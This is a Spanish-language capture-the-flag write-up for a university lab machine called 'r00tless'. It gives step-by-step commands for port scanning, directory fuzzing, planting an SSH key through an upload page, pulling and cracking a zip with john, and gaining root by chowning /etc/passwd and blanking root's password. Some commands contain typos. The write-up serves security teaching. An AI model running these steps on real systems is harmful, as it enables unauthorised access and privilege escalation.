WRITE UP CREADO POR JUAN DAVID RAMOS TREJOS 
EJERCICIO PARCIAL 1 CIBERSEGURIDAD r00tless

EJERCICIO REALIZADO CON LA AYUDA DEL WRITEUP DE ISMA

Iniciamos descargando el zip del ejercicio que en este caso es r00tless

una vez lo tengamos descargado realizamos el unzip 

(UNZIP r00tless.zip)

Una vez ya realizado el unzip lo que hacemos en inicializar nuestro laboratorio de la siguiente mandera:

sudo bash auto_deploy.sh r00tless.tar

Una vez ya inicializado nuestro laboratorio procedemos a realizar un ping para verificar que la maquina si este en funcionamiento

ping 172.18.0.2 y nos tendria que devolver algo asi 

![alt text](PING.jpg)

una vez verifiquemos que si se realizara el ping continuamos con el escaneo de puertos con el siguiente comando:

nmap -p- -sS -sC -sV -vvv --min-rate 5000 -Pn 172.18.0.2
 y nos tendra que devolver algo asi:
 ![alt text](<Puertos abiertos.png>)

 Como vemos uno de los puertos especificamente el puerto 80 contiene una ruta HTTP por lo cual sera la primera a la que nos dirigiremos, la ruta nos muestra lo siguiente 
![alt text](<pagina inicial.png>)

Una vez vemos esto procedemos a realizar fuzzing para ver si distinguimos algun fichero que nos sea util, el fuzzing lo realizamos de la siguiente manera

gobuster dir -u http://172.18.0.2/ -w /usr/share/dirbuster/wordlists/directory-list-2.3-medium.txt -x php,txt,html,py

NOTA: en muchas ocasiones al momento de realizar el fuzzing nuestra maquina podria dar error y es por los directorio por eso te recomiendo utilizar el siguiente comando para encontrar en donde se encuentra alojado el directorio

{sudo find / -type f -name "directory-list-2.3-medium.txt" 2>/dev/null}

una vez realizado el fuzzing nos deberia de dar lo siguiente: 

![alt text](fuzzing.jpg)

al realizar el fuzzing nos encontramos con algo nos llama la atencion y es un readme, el cual procedemos a visualizarlo en la ruta 172.18.0.2/readme.txt y nos arroja lo siguiente

![alt text](README.png)

Una vez realizado el fuzzing vemos que el readme nos indica que el archivo que subamos sera subido en un directorio .SSH de nuestra maquina victima, es porque que realizamos el siguiente comando:

enum4linux 172.18.0.2
![alt text](enum4linux.png)

lo cual nos arroja la siguiente lista de posibles usuarios:
![alt text](Posibles_usuarios.png)

como bien sabemos que todo lo que subamos ira directo al directorio .SSH, lo que haremos es generar una key y subirla a la maquina de la victima para eso realizaremos el siguiente comando:

ssh-keygen -t rsa -b 4096

![alt text](<creamos una llave autorizada.png>)

una vez creada la llave, lo que haremos es subirla como lo mencionamos anteriormente:

![alt text](<SUBIMOS EL ARCHIVO.png>)

una vez realizada la carga de la llave, lo que haremos es intentar con cada uno de los posibles usuarios que nos arrojo el comando de enum4linux para ver a cual podemos acceder, para poder empezar a acceder a cada uno de los posibles usuarios usamos el siguiente comando 

ssh -i /root/.ssh/id_rsa {NOMBRE DE USUARIO}

NOTA: ten encuenta que la direccion del directorio varia depenendiendo la configuracion de tu maquina, por eso al momento de crear la llave debes de estar atento y anotar la ruta en donde fue creada la llave

![alt text](<ACCEDER AL POSIBLE USUARIO.png>)

una vez estando adentro del usuario passamba, lo que haremos es investigar un poco acerca de los ficheros que contenga este usuario

dentro de los ficheros que se encontraron, encontramos un archivo .txt llamado note, lo que haremos a continuacion es abrir este archivo para ello usaremos el siguiente comando:

cat note.txt

al hacerle cat a este archivo veremos lo siguiente

![alt text](<posible contraseña passsamba.png>)

como vemos encontramos una posible contraseña para el posible usuario de samba, por ello trataremos de acceder a dicho usuario

para ello usamos 

su samba

![alt text](SAMBA.png)

Una vez dentro del usuario samba haremos lo mismo que con passamba empezaremos a buscar ficheros o archivos que puedan ser utiles para nosotros

para esto usamos el comando 

ls -trola

una vez realizada esta busquedad encontramos un archivo .SRV que puede llegar a ser una puerta para continuar con nuestro proceso

![alt text](SRV.png)

una vez alli adentro de este directorio empezamos a visualizar mas directorios que son de nuestro interes, por ende empezamos el escalado entre directorios hasta encontrar algo que sea valioso

en este caso despues de buscar y navegar entre los directorios vemos un archivo .zip

![alt text](SECRET.png)

una vez identificamos nuestro archivo de interes lo que haremos es pasarlo de la maquina victima hacia la maquina atacante

para ello lo que haremos es levantar un servido HTTP con la ayuda de python desde la maquina victima a traves del puerto 8080 con el siguiente comando:

python3 -m http.server 8080

![alt text](SERVIDOR.png)

una vez levantado nuestro servidor iremos a nuestra maquina y desde alli haremos una peticion wget hacia la maquina victima con el siguiente comando:

wget http://172.18.0.2/secret.zip

![alt text](PAQUETE.png)

una vez tengamos nuestro paquete dentro de nuestra maquina lo que haremos es crackearlo con ayuda de zip2john y john

para esto realizamos el siguiente comando:

* zip2john secret.zip > hash

![alt text](zip2john.png)

una vez ya hayamos finalizado el proceso de zip2john, lo que haremos es usar john para y el hash anterior para terminar de crackearlo, para ello usamos lo siguiente:

* john -w=/usr/share/wordlists/ rockyou hash

==========================

NOTA= al igual que en el fuzzing aqui tambien podria darte problemas por el directorio, en caso tal de que tengas problemas con el directorio deberas hacer lo siguiente 

* sudo find / -type f -name "rockyou.txt*" 2>/dev/null

despues de esto debes de fijarte si al terminacion no es .gz, en caso de que la terminacion sea .gz debes de ejecutar el siguiente comando:

* sudo gunzip -k /usr/share/ wordlists/rockyou.txt.gz 

una vez realizado esto ya estaria todo listo para volver a ejecutar el john

===========================

* john -w=/usr/share/wordlists/ rockyou hash


una vez realizado esto vemos que la contraseña que nos arroja es QWERT, con esta contraseña lo que haremos es extraer el .zip y ver que es lo que nos arroja

* unzip secret.txt

![alt text](JOHN.png)

al haber extraido el .zip lo que nos queda es un archivo .txt lo que haremos es abrirlo y ver que es lo que hay con el comando:

* cat secret.txt

como se puede observar en la imagen lo que nos arroja es un posible usuario y una contraseña encriptada, lo que haremos es pasarla a base 64 y ver cual es la verdadera contraseña para esto utilizaremos:

* echo '{CONTRASEÑA ENCRIPTADA}' | base64 -d

una vez realizado esto vemos cual es la verdadera contraseña

![alt text](PASSWORD.png)

una vez tengamos la verdadera contraseña lo que haremos es volver a nuestro usuario samba y escalaremos al nuevo usuario 

* su root-false

![alt text](ROOT-FALSE.png)

una vez dentro de root-false, haremos lo que hemos venido haciendo con los usuarios passamba y samba, navegar a traves de los directorios a ver que encontramos util, en este caso encontramos un archivo "MESSAGE.TXT" el cual nos servira:

* cat message.txt

el cual nos arroja el siguiente mensaje

![alt text](message.txt.png)

sabemos que hay un nuevo usuario llamado mario, despues de estar mirando y navegando por varios directorios entramos al directorio de /etc/apache2

* ls -trola /etc/apache2/sites-enabled/

una vez que realizamos este comando logramos ver como hay un segundo sitio habilitado con la ip 10.10.11.5

![alt text](SITE.png)

una vez encontramos esto lo que hacemos es realizar curl a la direccion ip encontrada con el siguiente comando: 

* curl -vvv -d 'username=mario&password=pinguinodemarioelmejor' http://10.10.11.5:80

![alt text](<CURL IP SUPER.png>)

una vez realizado esto vemos que nos arroja algo interesante y es una locacion llamada "super_secure_page/admin.php"

* curl -vvv http://10.10.11.5/ super_secure_page/admin.php/

![alt text](SUPER.png)

una vez aqui dentro, vemos algo mas interesante y es otra direccion llamada "ultramegatextosecret.txt" de igual forma que con las direcciones anteriores lo que hacemos es hacerle curl

* curl -vvv http://10.10.11.5/  ultramegatextosecret.txt

![alt text](ULTRA.png)

como vemos al hacerle curl a esta nueva direccion nos arroja un texto largo, a simple vista es algo comun y corriente sin mayor relevancia, mas sin embargo si nos ponemos a detallar hay palabras que se encuentran con caracteres especiales dentro de la escritura, lo cual es raro y nos da un indicio 

![alt text](LESS.png)

lo que el texto nos acaba de brinda es una contraseña y un posible usuario, volvemos nuevamente a nuestro usuario victima root-false e intentamos este nuevo usuario

![alt text](ACCESO_LESS.png)

una vez dentro utilizamos el comando:

* sudo -l 

este comando lo tulizamos para ver uqe podemos llegar a ejecutar con el usuario root sin necesidad de la contraseña

una vez ejecutamos este comando veremos que nos aparece 

* NOPASSWD: /bin/chown

vemos que se pueden ejecutar comandos con chown para cambiar al titular de los archivos, pero para esto haremos uso de una pagina llamada gtfobins la cual nos dara el comando exacto a ejecutar para modificar el archivo necesario

![alt text](CHWN.png)

para poder modificar el archivo usamos el comando:

* sudo chown less:less /etc/passwd

una vez realizamos esto accedemos al archivo /etc/passwd para ello necesitamos el comando:

* nano /etc/passwd

y lo que haremos es borrar la X que se encuentra en root

-------> root:x:0:0:root:/root:/bin/bahs y lo dejaremos de la siguiente forma

------> root::0:0:root:/root:/bin/bash

![alt text](root.png)

y finalmente accedemos al root con el comando:

* su root

y ya estaremos dentro de root

![alt text](END.png)

